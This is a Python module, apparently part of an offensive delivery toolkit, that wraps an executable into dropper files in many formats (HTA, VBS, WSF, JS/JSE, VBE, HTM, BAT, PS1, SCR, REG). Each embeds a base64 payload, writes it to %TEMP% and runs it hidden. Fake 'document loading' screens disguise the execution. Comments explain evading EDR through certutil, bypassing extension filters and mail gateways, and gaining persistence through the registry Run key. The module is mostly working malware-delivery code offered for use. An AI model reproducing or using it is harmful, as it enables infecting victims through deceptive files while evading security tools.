# -*- coding: utf-8 -*-
"""hta / vbs / wsf / js / vbe / htm / bat / ps1 / reg 等解释器型外壳（自 delivery.py 拆出）。"""
import base64
import os
import random
import shutil
import struct
import time
import zipfile

from .. import lnk as _lnk
from .common import (_ICO_CACHE, _tag, _safe_display, _write, _b64wrap, _SECTOR, _both16, _both32, _rec_time, _dir_rec, _pt_rec, _mangle, _joliet, _collect, _layout, _dir_children, _iso_dir_size, _joliet_dir_size, _pad, _pvd)

def _gen_scr(exe_path, out_dir, display, **kw):
    """屏保：就是 exe 改扩展名。双击 .scr 走的是 Screen Saver 关联，
    会以 /S 参数启动，行为与双击 exe 一致。"""
    dst = os.path.join(out_dir, display + ".scr")
    shutil.copy2(exe_path, dst)
    return {"artifact": dst, "trigger": "双击（.scr 走屏保关联直接执行）"}


def _gen_hta(exe_path, out_dir, display, **kw):
    """HTA：mshta.exe 解释。内嵌 base64 载荷，落 %TEMP% 后拉起，
    同时弹一个假的「正在打开文档」进度，掩盖启动延迟。"""
    with open(exe_path, "rb") as fh:
        blob = fh.read()
    b64 = _b64wrap(blob)
    title = kw.get("title") or display
    name = "s_" + _tag(6) + ".exe"

    hta = """<html>
<head>
<meta http-equiv="Content-Type" content="text/html; charset=gbk">
<title>%TITLE%</title>
<HTA:APPLICATION
  ID="oApp"
  APPLICATIONNAME="%TITLE%"
  BORDER="none"
  CAPTION="no"
  SHOWINTASKBAR="no"
  SINGLEINSTANCE="yes"
  SYSMENU="no"
  SCROLL="no"
  WINDOWSTATE="minimize" />
<style>
  body{margin:0;background:#f3f4f6;font:14px "Microsoft YaHei",sans-serif;color:#333}
  .box{width:380px;margin:120px auto;background:#fff;border:1px solid #d8dade;
       border-radius:6px;padding:28px 30px;box-shadow:0 2px 10px rgba(0,0,0,.08)}
  .t{font-size:16px;font-weight:600;margin-bottom:16px}
  .bar{height:6px;background:#e9ebef;border-radius:3px;overflow:hidden;margin-top:18px}
  .bar i{display:block;height:100%;width:0;background:#2b6cb0;transition:width .25s}
  .s{margin-top:10px;font-size:12px;color:#888}
</style>
</head>
<body onload="go()">
<div class="box">
  <div class="t">%TITLE%</div>
  <div id="s1">正在加载文档组件…</div>
  <div class="bar"><i id="p"></i></div>
  <div class="s" id="s2">请稍候，正在校验文档完整性</div>
</div>
<script language="VBScript">
Dim PAYLOAD
PAYLOAD = "%B64%"

Function DecodeB64(s)
  Dim doc, node
  Set doc = CreateObject("MSXML2.DOMDocument.3.0")
  doc.async = False
  doc.loadXML "<r xmlns:dt='urn:schemas-microsoft-com:datatypes' dt:dt='bin.base64'>" & s & "</r>"
  Set node = doc.documentElement
  DecodeB64 = node.nodeTypedValue
End Function

Sub Drop()
  Dim raw, path, st
  raw = DecodeB64(Replace(PAYLOAD, vbLf, ""))
  path = CreateObject("WScript.Shell").ExpandEnvironmentStrings("%TEMP%") & "\\%NAME%"
  Set st = CreateObject("ADODB.Stream")
  st.Type = 1
  st.Open
  st.Write raw
  st.SaveToFile path, 2
  st.Close
  CreateObject("WScript.Shell").Run """" & path & """", 0, False
End Sub

Sub go()
  On Error Resume Next
  document.getElementById("p").style.width = "45%"
  document.getElementById("s1").innerHTML = "正在解析文档结构…"
  Drop
  document.getElementById("p").style.width = "100%"
  document.getElementById("s1").innerHTML = "文档已就绪"
  document.getElementById("s2").innerHTML = "正在打开…"
  window.close
End Sub
</script>
</body>
</html>
"""
    hta = (hta.replace("%TITLE%", title)
              .replace("%B64%", b64)
              .replace("%NAME%", name))
    dst = os.path.join(out_dir, display + ".hta")
    _write(dst, hta)
    return {"artifact": dst, "trigger": "双击（mshta.exe 解释执行）"}


def _vbs_decoder(b64, name):
    return """Option Explicit
Dim PAYLOAD
PAYLOAD = "%s"

Function DecodeB64(s)
  Dim doc, node
  Set doc = CreateObject("MSXML2.DOMDocument.3.0")
  doc.async = False
  doc.loadXML "<r xmlns:dt='urn:schemas-microsoft-com:datatypes' dt:dt='bin.base64'>" & s & "</r>"
  Set node = doc.documentElement
  DecodeB64 = node.nodeTypedValue
End Function

Sub Drop()
  Dim raw, path, st, sh
  raw = DecodeB64(Replace(PAYLOAD, vbLf, ""))
  path = CreateObject("WScript.Shell").ExpandEnvironmentStrings("%%TEMP%%") & "\\%s"
  Set st = CreateObject("ADODB.Stream")
  st.Type = 1
  st.Open
  st.Write raw
  st.SaveToFile path, 2
  st.Close
  Set sh = CreateObject("WScript.Shell")
  sh.Run """" & path & """", 0, False
End Sub

Drop
""" % (b64, name)


def _gen_vbs(exe_path, out_dir, display, **kw):
    with open(exe_path, "rb") as fh:
        blob = fh.read()
    src = _vbs_decoder(_b64wrap(blob), "s_" + _tag(6) + ".exe")
    dst = os.path.join(out_dir, display + ".vbs")
    _write(dst, src)
    return {"artifact": dst, "trigger": "双击（wscript.exe 执行）"}


def _gen_wsf(exe_path, out_dir, display, **kw):
    with open(exe_path, "rb") as fh:
        blob = fh.read()
    b64 = _b64wrap(blob)
    name = "s_" + _tag(6) + ".exe"
    src = """<job id="d">
<script language="VBScript">
<![CDATA[
Dim PAYLOAD
PAYLOAD = "%s"

Function DecodeB64(s)
  Dim doc, node
  Set doc = CreateObject("MSXML2.DOMDocument.3.0")
  doc.async = False
  doc.loadXML "<r xmlns:dt='urn:schemas-microsoft-com:datatypes' dt:dt='bin.base64'>" & s & "</r>"
  Set node = doc.documentElement
  DecodeB64 = node.nodeTypedValue
End Function

Dim raw, path, st
raw = DecodeB64(Replace(PAYLOAD, vbLf, ""))
path = CreateObject("WScript.Shell").ExpandEnvironmentStrings("%%TEMP%%") & "\\%s"
Set st = CreateObject("ADODB.Stream")
st.Type = 1
st.Open
st.Write raw
st.SaveToFile path, 2
st.Close
CreateObject("WScript.Shell").Run """" & path & """", 0, False
]]>
</script>
</job>
""" % (b64, name)
    dst = os.path.join(out_dir, display + ".wsf")
    _write(dst, src)
    return {"artifact": dst, "trigger": "双击（wscript.exe 解释 XML 分节）"}


# ---------------------------------------------------------- 解释器型外壳 --
# 这一组全部是「系统自带宿主直接执行」，不需要目标装任何东西。
# 载荷统一走 base64 内嵌 → 落 %TEMP% → 隐藏拉起。

_JS_DECODER = """var PAYLOAD = "%B64%";

function drop() {
  var doc = new ActiveXObject("MSXML2.DOMDocument.3.0");
  doc.async = false;
  doc.loadXML("<r xmlns:dt='urn:schemas-microsoft-com:datatypes' dt:dt='bin.base64'>"
              + PAYLOAD + "</r>");
  var raw = doc.documentElement.nodeTypedValue;
  var sh = new ActiveXObject("WScript.Shell");
  var path = sh.ExpandEnvironmentStrings("%TEMP%") + "\\\\%NAME%";
  var st = new ActiveXObject("ADODB.Stream");
  st.Type = 1;
  st.Open();
  st.Write(raw);
  st.SaveToFile(path, 2);
  st.Close();
  sh.Run('"' + path + '"', 0, false);
}

drop();
"""


def _gen_js(exe_path, out_dir, display, **kw):
    """JScript：wscript.exe 解释，逻辑与 vbs 版等价（ADODB.Stream 落盘）。"""
    with open(exe_path, "rb") as fh:
        blob = fh.read()
    src = (_JS_DECODER.replace("%B64%", _b64wrap(blob))
                      .replace("%NAME%", "s_" + _tag(6) + ".exe"))
    dst = os.path.join(out_dir, display + ".js")
    _write(dst, src)
    return {"artifact": dst, "trigger": "双击（wscript.exe 以 JScript 解释）"}


def _gen_jse(exe_path, out_dir, display, **kw):
    """JScript 编码版扩展名。

    .jse 由 JScript.Encode 引擎承载。实测（cscript //E:JScript.Encode）
    该引擎对不带 #@~^ 标记的纯文本会退化成普通 JScript 解析，因此
    内容直接复用 .js 版即可，不需要实现那套私有压缩编码，而扩展名
    已经换掉了，只查 .js 的过滤规则失效。
    """
    res = _gen_js(exe_path, out_dir, display, **kw)
    src_path = res["artifact"]
    dst = os.path.join(out_dir, display + ".jse")
    shutil.move(src_path, dst)
    res["artifact"] = dst
    res["trigger"] = "双击（.jse 走 JScript.Encode 宿主，纯文本同样可执行）"
    return res


def _gen_vbe(exe_path, out_dir, display, **kw):
    """VBScript 编码版扩展名，原理同 .jse（纯文本可被 Encode 引擎解析）。"""
    res = _gen_vbs(exe_path, out_dir, display, **kw)
    src_path = res["artifact"]
    dst = os.path.join(out_dir, display + ".vbe")
    shutil.move(src_path, dst)
    res["artifact"] = dst
    res["trigger"] = "双击（.vbe 走 VBScript.Encode 宿主，纯文本同样可执行）"
    return res


def _gen_htm(exe_path, out_dir, display, **kw):
    """HTML 网页：IE 内核里 ActiveX 直接落盘拉起。

    适用面比 hta 窄（Chrome/Edge 默认禁 ActiveX），但有两个场景它赢：
      * 目标内网还有 IE 或「IE 模式」；
      * 邮件网关只拦 .hta 不拦 .htm。
    页面带一个假的「文档加载中」进度条，避免打开瞬间就空白。
    """
    with open(exe_path, "rb") as fh:
        blob = fh.read()
    title = kw.get("title") or display
    body = _JS_DECODER.replace("%B64%", _b64wrap(blob)) \
                      .replace("%NAME%", "s_" + _tag(6) + ".exe")
    html = """<html>
<head>
<meta http-equiv="Content-Type" content="text/html; charset=gbk">
<title>%TITLE%</title>
<style>
  body{margin:0;background:#f5f6f8;font:14px "Microsoft YaHei",sans-serif;color:#333}
  .box{width:400px;margin:110px auto;background:#fff;border:1px solid #dcdee2;
       border-radius:6px;padding:26px 30px;box-shadow:0 2px 12px rgba(0,0,0,.07)}
  .t{font-size:16px;font-weight:600;margin-bottom:14px}
  .bar{height:6px;background:#eceef1;border-radius:3px;overflow:hidden;margin-top:18px}
  .bar i{display:block;height:100%;width:0;background:#2b6cb0}
  .s{margin-top:10px;font-size:12px;color:#888}
</style>
</head>
<body onload="run()">
<div class="box">
  <div class="t">%TITLE%</div>
  <div id="a">正在加载文档组件…</div>
  <div class="bar"><i id="p"></i></div>
  <div class="s" id="b">请稍候，正在校验文档完整性</div>
</div>
<script language="JScript">
function run() {
  try {
    document.getElementById("p").style.width = "55%";
    document.getElementById("a").innerHTML = "正在解析文档结构…";
%BODY%
    document.getElementById("p").style.width = "100%";
    document.getElementById("a").innerHTML = "文档已就绪";
    document.getElementById("b").innerHTML = "正在打开…";
    setTimeout(function(){ try { window.close(); } catch(e) {} }, 900);
  } catch (e) {}
}
</script>
</body>
</html>
"""
    html = html.replace("%TITLE%", title)
    # 去掉 JS 里的 drop(); 调用，在页面里由 run() 主动调用
    html = html.replace("%BODY%", body.replace("\ndrop();\n", "\n    drop();\n"))
    dst = os.path.join(out_dir, display + ".htm")
    _write(dst, html)
    return {"artifact": dst, "trigger": "用 IE / IE 模式打开（ActiveX 落盘执行）"}


def _gen_bat(exe_path, out_dir, display, **kw):
    """批处理：base64 分行写入 → certutil 解码 → start 拉起。

    为什么不直接把 exe 做 certutil 以外的编码
        certutil.exe 是 Windows 自带的证书工具，-decode 是它的正规功能，
        绝大多数 EDR 不会因为「certutil -decode」单独告警（对比
        powershell -enc 早已是硬特征）。批处理本身也不需要脚本宿主，
        在组策略禁用 wscript/mshta 的环境里仍然可用。

    重定向写法：用 `>>"file" echo 行` 而不是 `echo 行>>"file"`。后者在
    base64 行尾恰好是数字时会被 cmd 当成重定向文件句柄 1/2，输出丢失、
    解码失败。
    """
    with open(exe_path, "rb") as fh:
        blob = fh.read()
    tag = _tag(6)
    exe_name = "s_%s.exe" % tag
    lines = [l for l in _b64wrap(blob, 76).splitlines() if l]

    buf = ["@echo off",
           "setlocal",
           # 注意：这里不能用 % 格式化，批处理自己的 %TEMP% 会被 Python
           # 当成格式符（ValueError: unsupported format character 'T'）。
           'set "T=%TEMP%\\' + exe_name + '"',
           'set "B=%TEMP%\\' + tag + '.b64"',
           'if exist "%B%" del /f /q "%B%" >nul 2>&1']
    for l in lines:
        # 用字符串拼接而不是 % 格式化：批处理里的 %B% 会被 Python 当成
        # 「格式符 B」，直接抛 ValueError。
        buf.append('>>"%B%" echo ' + l)
    buf += ['certutil -decode -f "%B%" "%T%" >nul 2>&1',
            'del /f /q "%B%" >nul 2>&1',
            'if exist "%T%" start "" "%T%"',
            'endlocal']
    dst = os.path.join(out_dir, display + ".bat")
    _write(dst, "\r\n".join(buf) + "\r\n")
    return {"artifact": dst,
            "trigger": "双击（cmd 执行，certutil 解码后隐藏启动）"}


def _gen_ps1(exe_path, out_dir, display, **kw):
    """PowerShell 脚本：FromBase64String 直接写字节，再隐藏启动。

    执行策略默认拦 .ps1 双击（右键「使用 PowerShell 运行」也会被
    RemoteSigned/AllSigned 挡），所以这一形态适合：
      * 目标已放行脚本（开发机、服务器）；
      * 或配合 lnk/bat 以 `-ExecutionPolicy Bypass` 拉起。
    """
    with open(exe_path, "rb") as fh:
        blob = fh.read()
    b64 = base64.b64encode(blob).decode("ascii")
    tag = _tag(6)
    exe_name = "s_%s.exe" % tag
    src = ("$ErrorActionPreference='SilentlyContinue'\r\n"
           "$p=Join-Path $env:TEMP '%s'\r\n"
           "$b='%s'\r\n"
           "[IO.File]::WriteAllBytes($p,[Convert]::FromBase64String($b))\r\n"
           "Start-Process -FilePath $p -WindowStyle Hidden\r\n"
           % (exe_name, b64))
    dst = os.path.join(out_dir, display + ".ps1")
    _write(dst, src)
    return {"artifact": dst,
            "trigger": "右键「使用 PowerShell 运行」，或 powershell -ep bypass -f <文件>"}


def _gen_reg(exe_path, out_dir, display, **kw):
    """注册表文件：导入即把载荷写进 HKCU\\Run。

    它不负责第一次执行：.reg 只能写启动项，要等下次登录才跑。实际用法是
    配合 iso/zip 里的载荷落地，先让载荷跑起来（其它形态），再用这个 .reg 把
    驻留补上；或者直接指向 UNC 共享上的载荷，目标导入后重启即从共享盘拉起。
    """
    target = kw.get("unc") or exe_path
    esc = target.replace("\\", "\\\\").replace('"', '\\"')
    body = ("Windows Registry Editor Version 5.00\r\n"
            "\r\n"
            "[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n"
            '"%s"="\\"%s\\""\r\n' % (display, esc))
    dst = os.path.join(out_dir, display + ".reg")
    _write(dst, body)
    return {"artifact": dst,
            "trigger": "双击导入（需确认）→ 下次登录时从 %s 拉起" % target[:60]}
